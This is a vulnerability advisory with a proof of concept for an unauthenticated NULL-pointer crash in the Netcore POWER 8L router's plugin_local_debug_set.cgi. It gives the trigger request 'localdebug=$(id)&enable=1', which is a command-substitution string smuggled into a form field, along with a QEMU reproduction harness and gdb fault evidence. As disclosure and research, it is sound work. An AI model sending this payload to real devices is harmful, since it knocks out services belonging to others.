# Netcore POWER 8L

- Vendor: Netcore
- Product: POWER 8L
- Firmware Version: V3.0.8.904
- Vulnerability Type: Unauthenticated NULL Pointer Dereference DoS (CWE-476)

## Overview

`plugin_local_debug_set.cgi` is a session-exempt (`perm=255`) action. With the payload `localdebug=$(id)&enable=1`, the handler obtains a NULL form value and passes it to `strcmp` without validation near `0x4293f4`, causing an invalid read in libc and a crash of the CGI child process. A remote unauthenticated attacker can trigger this.

Reproduction command (QEMU user-mode harness, **not HTTP**):

`CUR_USER_PERM=1 /usr/bin/timeout 8 chroot /tmp/p8lmnt /qemu-mipsel-static /launcher31 /tmp/p8lh/plugin_local_debug_set.cgi 'localdebug=$(id)&enable=1'`

(Single quotes prevent the host shell from expanding `$(id)`.) The source report's request notation is `GET /cgi-bin/cgitest.cgi  (action=plugin_local_debug_set.cgi)  localdebug=$(id)&enable=1`; the action is supplied as `argv[0]`.

## Vulnerability Details

Trigger chain:

1. Request: `localdebug=$(id)&enable=1`.
2. The `get_form_value` path yields NULL (the source groups this with the filter/NULL-handling family).
3. The handler performs a `strcmp` against `"enable"` near `0x4293f4`.
4. libc `strcmp` dereferences the null pointer and the CGI child process crashes.

```
handler     0x00429370  (plugin_local_debug_set.cgi)
comparison  0x004293f4  -> strcmp(NULL, "enable")
faulting pc 0x3fc55d30  (libc strcmp: lbu v1,0(a0)), a0=0x0, a1=0x475b00("enable")
```

Handler address: `0x00429370`. `$(id)` is the trigger string in this PoC, not evidence of command execution. The source does not further explain the character-by-character relationship between its listed filter set and the literal `$(id)` payload; this report preserves that limitation and relies on the original payload and gdb `a0=0x0` evidence rather than adding unverified filtering detail.

**Key pitfalls**: ① wrap the payload in single quotes so the host shell does not expand `$(id)` before it reaches the CGI; ② `$(id)` is a trigger string, not proof of command execution — the broader 340+ request test produced no canary; ③ the action is passed as `argv[0]` via one `cgitest.cgi` copy per action; ④ the CGI writes its response over fd 31, so a plain chroot+exec shows no response — use `launcher31`; ⑤ `$ROOT/var/tmp/p8lh` (host) and `/tmp/p8lh` (chroot) must be the same mapped directory.

## Proof of Concept

Everything needed is below. The harness source, environment setup and attack commands are all reproduced; no external file is required.

### Environment setup (self-contained)

Only operate in a local authorised environment (original lab host `192.168.35.137`, user `iotsec-zone` / `iot`). QEMU user-mode harness: rootfs is the FirmAE scratch/5 image mounted at `/tmp/p8lmnt`; run `chroot /tmp/p8lmnt /qemu-mipsel-static /launcher31 /tmp/p8lh/<action>.cgi '<query>'`.

`launcher31` is the harness that runs a CGI with its response fd on fd 31 and echoes it to stdout. Its original binary is not preserved, but its behaviour (`pipe` → `dup2(fd31)` → `execv`) is fully reproducible with this equivalent C source:

```c
/* launcher31.c - minimal CGI harness: run a CGI with its response fd on fd 31.
 * Equivalent reconstruction of the observed harness behaviour.
 * Compile: gcc -O2 -o launcher31 launcher31.c
 * Install the resulting binary as /launcher31 inside the rootfs.
 */
#include <unistd.h>
#include <stdlib.h>
#include <stdio.h>
#include <sys/wait.h>

int main(int argc, char **argv) {
    int p[2];
    if (argc < 2) { fprintf(stderr, "usage: %s <cgi> [query]\n", argv[0]); return 2; }
    if (pipe(p)) { perror("pipe"); return 2; }
    pid_t pid = fork();
    if (pid == 0) {
        close(p[0]);
        if (dup2(p[1], 31) < 0) { perror("dup2"); _exit(127); }
        close(p[1]);
        char *cargv[] = { argv[1], (argc > 2 ? argv[2] : NULL), NULL };
        execv(argv[1], cargv);
        perror("execv"); _exit(127);
    }
    close(p[1]);
    char buf[8192]; ssize_t n;
    while ((n = read(p[0], buf, sizeof buf)) > 0) fwrite(buf, 1, n, stdout);
    close(p[0]);
    int st; waitpid(pid, &st, 0);
    return 0;
}
```

```bash
gcc -O2 -o launcher31 launcher31.c
cp launcher31 /tmp/p8lmnt/launcher31

ROOT=/tmp/p8lmnt
H=$ROOT/var/tmp/p8lh
mkdir -p "$H"
[ -f "$H/plugin_local_debug_set.cgi" ] || cp -f $ROOT/web/cgi-bin/cgitest.cgi "$H/plugin_local_debug_set.cgi"
```

System-level Web-stack startup (from the source material's appendix A, if needed):

```bash
sudo qemu-system-mipsel -m 384 -M malta -name p8l \
  -kernel /home/iotsec-zone/Tools/FirmAE/binaries/vmlinux.mipsel.4 \
  -drive if=ide,format=raw,file=/home/iotsec-zone/Tools/FirmAE/scratch/5/image.raw \
  -append "root=/dev/sda1 console=ttyS0 nandsim.parts=64,64,64,64,64,64,64,64,64,64 rdinit=/firmadyne/preInit.sh rw debug ignore_loglevel print-fatal-signals=1 FIRMAE_NET=true FIRMAE_NVRAM=true FIRMAE_KERNEL=true FIRMAE_ETC=true user_debug=0 firmadyne.syscall=1" \
  -serial file:/var/tmp/p8l.serial.log -serial unix:/tmp/qemu.p8l.S1,server,nowait \
  -monitor unix:/tmp/qemu.p8l,server,nowait -display none \
  -device e1000,netdev=net0 -netdev tap,id=net0,ifname=tap5_0,script=no -daemonize
# guest: tap5_0=192.168.0.2/24, br0=192.168.0.1
ip link set eth0 up
brctl addif br0 eth0
/firmadyne/busybox setsid /bin/boa -p /web -f /etc/boa.conf </dev/null >/tmp/boa.out 2>&1 &
```

### Step 1 — trigger the NULL dereference

```bash
ROOT=/tmp/p8lmnt
H=$ROOT/var/tmp/p8lh
[ -f "$H/plugin_local_debug_set.cgi" ] || cp -f $ROOT/web/cgi-bin/cgitest.cgi "$H/plugin_local_debug_set.cgi"
CUR_USER_PERM=1 /usr/bin/timeout 8 chroot $ROOT /qemu-mipsel-static /launcher31 /tmp/p8lh/plugin_local_debug_set.cgi 'localdebug=$(id)&enable=1'
```

Expected: the current CGI process SIGSEGVs and the connection is reset (the generic fuzz script detects `uncaught target signal`; dedicated scripts detect `signal 11`).

### Step 2 — confirm the fault site with gdb

```text
plugin_local_debug_set.cgi:   pc=0x3fc55d30, ra=0x4293f8, a0=0x0, a1=0x475b00("enable")
```

Expected: faulting PC `0x3fc55d30` in libc `strcmp`, return address `0x4293f8` matching the handler call site `0x4293f4`, comparison operands `a0=0x0` and `a1=0x475b00("enable")`.

## Impact

An unauthenticated attacker can repeatedly crash CGI child processes, causing limited denial of service. Boa forks per request; the evidence does not show a main-service crash, PC control, or command execution. `$(id)` does not mean `id` ran, and the broader 340+ request test produced no command-execution canary. CVSS 3.1 vector `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:L`, suggested score **5.3 (Medium)**.

## Reproduction Result

Dynamic QEMU user-mode reproduction with gdb register evidence:

```
plugin_local_debug_set.cgi:   pc=0x3fc55d30, ra=0x4293f8, a0=0x0, a1=0x475b00("enable")
```

- Handler call site: `0x4293f4`; return address: `0x4293f8`.
- Faulting PC: `0x3fc55d30` in libc `strcmp`.
- Operands: `a0=0x0`, `a1=0x475b00("enable")`.
- Residual: the filter-set-to-`$(id)` mapping is not expanded; impact is not extended to RCE or main-service DoS.
- No complete HTTP response body was preserved in the source material. Only local authorised emulation was used; no real device or online service was contacted.
